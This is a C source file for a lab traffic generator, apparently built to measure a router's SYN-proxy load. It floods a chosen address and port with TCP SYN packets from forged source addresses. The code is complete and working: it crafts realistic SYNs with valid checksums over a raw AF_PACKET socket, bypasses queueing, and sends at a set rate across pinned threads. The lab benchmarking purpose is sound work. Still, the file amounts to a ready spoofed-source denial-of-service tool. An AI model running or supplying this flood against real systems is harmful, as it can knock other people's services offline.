/* synproxytrace lab: a SYN flood of forged sources over an AF_PACKET socket.
 *
 *   gen <ifname> <dst mac> <src mac> <dst ip> <dport> <rate a second, all threads>
 *       <threads> <first cpu> <seconds>
 *
 * Each thread is pinned to cpu first+i and sends its share of the rate in
 * batches of 64 frames by sendmmsg, paced by CLOCK_MONOTONIC. Every frame is
 * a SYN as Linux sends one (MSS 1460, SACK permitted, timestamps, window scale
 * 7: 60 bytes of IP), from a source address in 100.64.0.0/10 and a source port
 * drawn anew, with correct checksums. Prints per thread and in total what was
 * sent and the rate reached.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <linux/if_packet.h>
#include <net/ethernet.h>
#include <net/if.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define BATCH 64
#define FRAMES 65536
#define FLEN (14 + 20 + 40)

static unsigned char dmac[6], smac[6];
static uint32_t daddr;
static uint16_t dport;
static int ifindex;
static double per_thread;
static double seconds;
static int first_cpu;

struct result {
	unsigned long sent;
	double took;
};

static uint64_t now_ns(void)
{
	struct timespec t;
	clock_gettime(CLOCK_MONOTONIC, &t);
	return (uint64_t)t.tv_sec * 1000000000ull + t.tv_nsec;
}

static uint16_t fold(uint32_t sum)
{
	while (sum >> 16)
		sum = (sum & 0xffff) + (sum >> 16);
	return (uint16_t)~sum;
}

static uint32_t add(const void *p, size_t n, uint32_t sum)
{
	const uint8_t *b = p;
	for (size_t i = 0; i + 1 < n; i += 2)
		sum += (uint32_t)(b[i] << 8 | b[i + 1]);
	if (n & 1)
		sum += (uint32_t)(b[n - 1] << 8);
	return sum;
}

static uint64_t xs(uint64_t *s)
{
	uint64_t x = *s;
	x ^= x << 13;
	x ^= x >> 7;
	x ^= x << 17;
	return *s = x;
}

static void frame(unsigned char *f, uint64_t *seed)
{
	uint64_t r = xs(seed);
	uint32_t saddr = htonl(0x64400000u | (uint32_t)(r & 0x3fffff));
	uint16_t sport = htons((uint16_t)(1024 + ((r >> 24) % 64000)));
	uint32_t seq = htonl((uint32_t)(r >> 32));
	uint32_t tsval = htonl((uint32_t)xs(seed));
	memcpy(f, dmac, 6);
	memcpy(f + 6, smac, 6);
	f[12] = 0x08, f[13] = 0x00;
	unsigned char *ip = f + 14, *th = ip + 20;
	memset(ip, 0, 60);
	ip[0] = 0x45;
	ip[2] = 0, ip[3] = 60;
	ip[6] = 0x40; /* DF */
	ip[8] = 64;
	ip[9] = 6;
	memcpy(ip + 12, &saddr, 4);
	memcpy(ip + 16, &daddr, 4);
	uint16_t c = htons(fold(add(ip, 20, 0)));
	memcpy(ip + 10, &c, 2);
	memcpy(th, &sport, 2);
	memcpy(th + 2, &dport, 2);
	memcpy(th + 4, &seq, 4);
	th[12] = 10 << 4;
	th[13] = 0x02;
	th[14] = 0xfa, th[15] = 0xf0; /* 64240 */
	unsigned char opt[20] = {2, 4, 0x05, 0xb4, 4, 2, 8, 10, 0, 0, 0, 0, 0, 0, 0, 0, 1, 3, 3, 7};
	memcpy(opt + 8, &tsval, 4);
	memcpy(th + 20, opt, 20);
	uint32_t sum = 0;
	sum = add(ip + 12, 8, sum);
	sum += 6 + 40;
	sum = add(th, 40, sum);
	c = htons(fold(sum));
	memcpy(th + 16, &c, 2);
}

static void *run(void *arg)
{
	long i = (long)arg;
	struct result *res = calloc(1, sizeof(*res));
	cpu_set_t set;
	CPU_ZERO(&set);
	CPU_SET(first_cpu + (int)i, &set);
	if (pthread_setaffinity_np(pthread_self(), sizeof(set), &set))
		perror("affinity");
	int fd = socket(AF_PACKET, SOCK_RAW, 0);
	if (fd < 0) {
		perror("socket");
		exit(2);
	}
	int one = 1;
	if (setsockopt(fd, SOL_PACKET, PACKET_QDISC_BYPASS, &one, sizeof(one)))
		perror("qdisc bypass");
	struct sockaddr_ll ll = {.sll_family = AF_PACKET, .sll_ifindex = ifindex,
				 .sll_protocol = htons(ETH_P_IP), .sll_halen = 6};
	memcpy(ll.sll_addr, dmac, 6);
	if (bind(fd, (struct sockaddr *)&ll, sizeof(ll))) {
		perror("bind");
		exit(2);
	}
	unsigned char *frames = malloc((size_t)FRAMES * FLEN);
	uint64_t seed = 0x9e3779b97f4a7c15ull * (uint64_t)(i + 1);
	for (int k = 0; k < FRAMES; k++)
		frame(frames + (size_t)k * FLEN, &seed);
	struct mmsghdr msgs[BATCH];
	struct iovec iov[BATCH];
	memset(msgs, 0, sizeof(msgs));
	uint64_t start = now_ns(), end = start + (uint64_t)(seconds * 1e9);
	double gap = 1e9 / per_thread;
	unsigned long sent = 0;
	int k = 0;
	for (;;) {
		uint64_t t = now_ns();
		if (t >= end)
			break;
		double due = (double)(t - start) / gap;
		if ((double)sent >= due) {
			/* sleep, not spin: the processor time measured is the router's */
			uint64_t next = start + (uint64_t)((double)sent * gap);
			struct timespec ts = {.tv_sec = (time_t)(next / 1000000000ull),
					      .tv_nsec = (long)(next % 1000000000ull)};
			clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &ts, NULL);
			continue;
		}
		for (int b = 0; b < BATCH; b++) {
			iov[b].iov_base = frames + (size_t)k * FLEN;
			iov[b].iov_len = FLEN;
			msgs[b].msg_hdr.msg_iov = &iov[b];
			msgs[b].msg_hdr.msg_iovlen = 1;
			k = (k + 1) % FRAMES;
		}
		int n = sendmmsg(fd, msgs, BATCH, 0);
		if (n > 0)
			sent += (unsigned long)n;
		else if (errno != ENOBUFS && errno != EAGAIN)
			perror("sendmmsg");
	}
	res->sent = sent;
	res->took = (double)(now_ns() - start) / 1e9;
	return res;
}

static void mac(const char *s, unsigned char *m)
{
	if (sscanf(s, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx", &m[0], &m[1], &m[2], &m[3], &m[4], &m[5]) != 6) {
		fprintf(stderr, "bad mac %s\n", s);
		exit(2);
	}
}

int main(int argc, char **argv)
{
	if (argc != 10) {
		fprintf(stderr, "usage: gen <if> <dmac> <smac> <dip> <dport> <rate> <threads> <cpu> <s>\n");
		return 2;
	}
	ifindex = (int)if_nametoindex(argv[1]);
	mac(argv[2], dmac);
	mac(argv[3], smac);
	inet_pton(AF_INET, argv[4], &daddr);
	dport = htons((uint16_t)atoi(argv[5]));
	double rate = atof(argv[6]);
	int threads = atoi(argv[7]);
	first_cpu = atoi(argv[8]);
	seconds = atof(argv[9]);
	per_thread = rate / threads;
	pthread_t t[256];
	for (long i = 0; i < threads; i++)
		pthread_create(&t[i], NULL, run, (void *)i);
	unsigned long total = 0;
	double took = 0;
	for (long i = 0; i < threads; i++) {
		struct result *r;
		pthread_join(t[i], (void **)&r);
		printf("gen thread %ld sent %lu in %.3f s\n", i, r->sent, r->took);
		total += r->sent;
		if (r->took > took)
			took = r->took;
	}
	printf("gen total %lu in %.3f s rate %.0f/s\n", total, took, (double)total / took);
	return 0;
}
